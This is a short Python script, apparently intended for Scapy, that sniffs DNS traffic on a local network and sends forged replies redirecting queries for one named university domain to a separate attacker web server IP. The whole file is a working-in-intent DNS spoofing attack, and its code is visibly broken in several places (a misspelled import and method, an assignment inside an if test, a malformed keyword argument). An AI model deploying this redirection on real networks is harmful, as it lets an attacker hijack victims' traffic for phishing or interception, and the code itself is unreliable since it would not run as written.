from scrapy.all import *


# Define the target IP and the fake DNS response IP
target_ip = "192.168.1.7" # Change this to the IP address of the target device
fake_ip = "192.168.1.8"   # Change this to the IP address of you web server

def dns_spoof(pkt):
    if pkt.haslayer(DNS) and pkt.getlayer().qr == 0:
        dns_query = pkt.getlayer(DNS).qd.qname.deconde()
        if dns_query = "www.arh.bg.ac.rs.":
            print(f"Redirecting {dns_query} to {fake_ip}")
            # Create a fake DNS response
            
            dns_response = IP(src=pkt[IP].dst, dst=pkt[IP].src) / \ 
                           UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) / \
                           DNS(id=pkt[DNS].id, qr=1, aa-1, qd=pkt[DNS].qd, \
                               an=DNSRR(rrname=pkt[DNS].qd.qname, ttl=10, rdata=fake_ip))
            send(dns_response)
            
# Set up sniffing
sniff(filter="udp port 53", prn=dns_spoof, store=0)
                
                 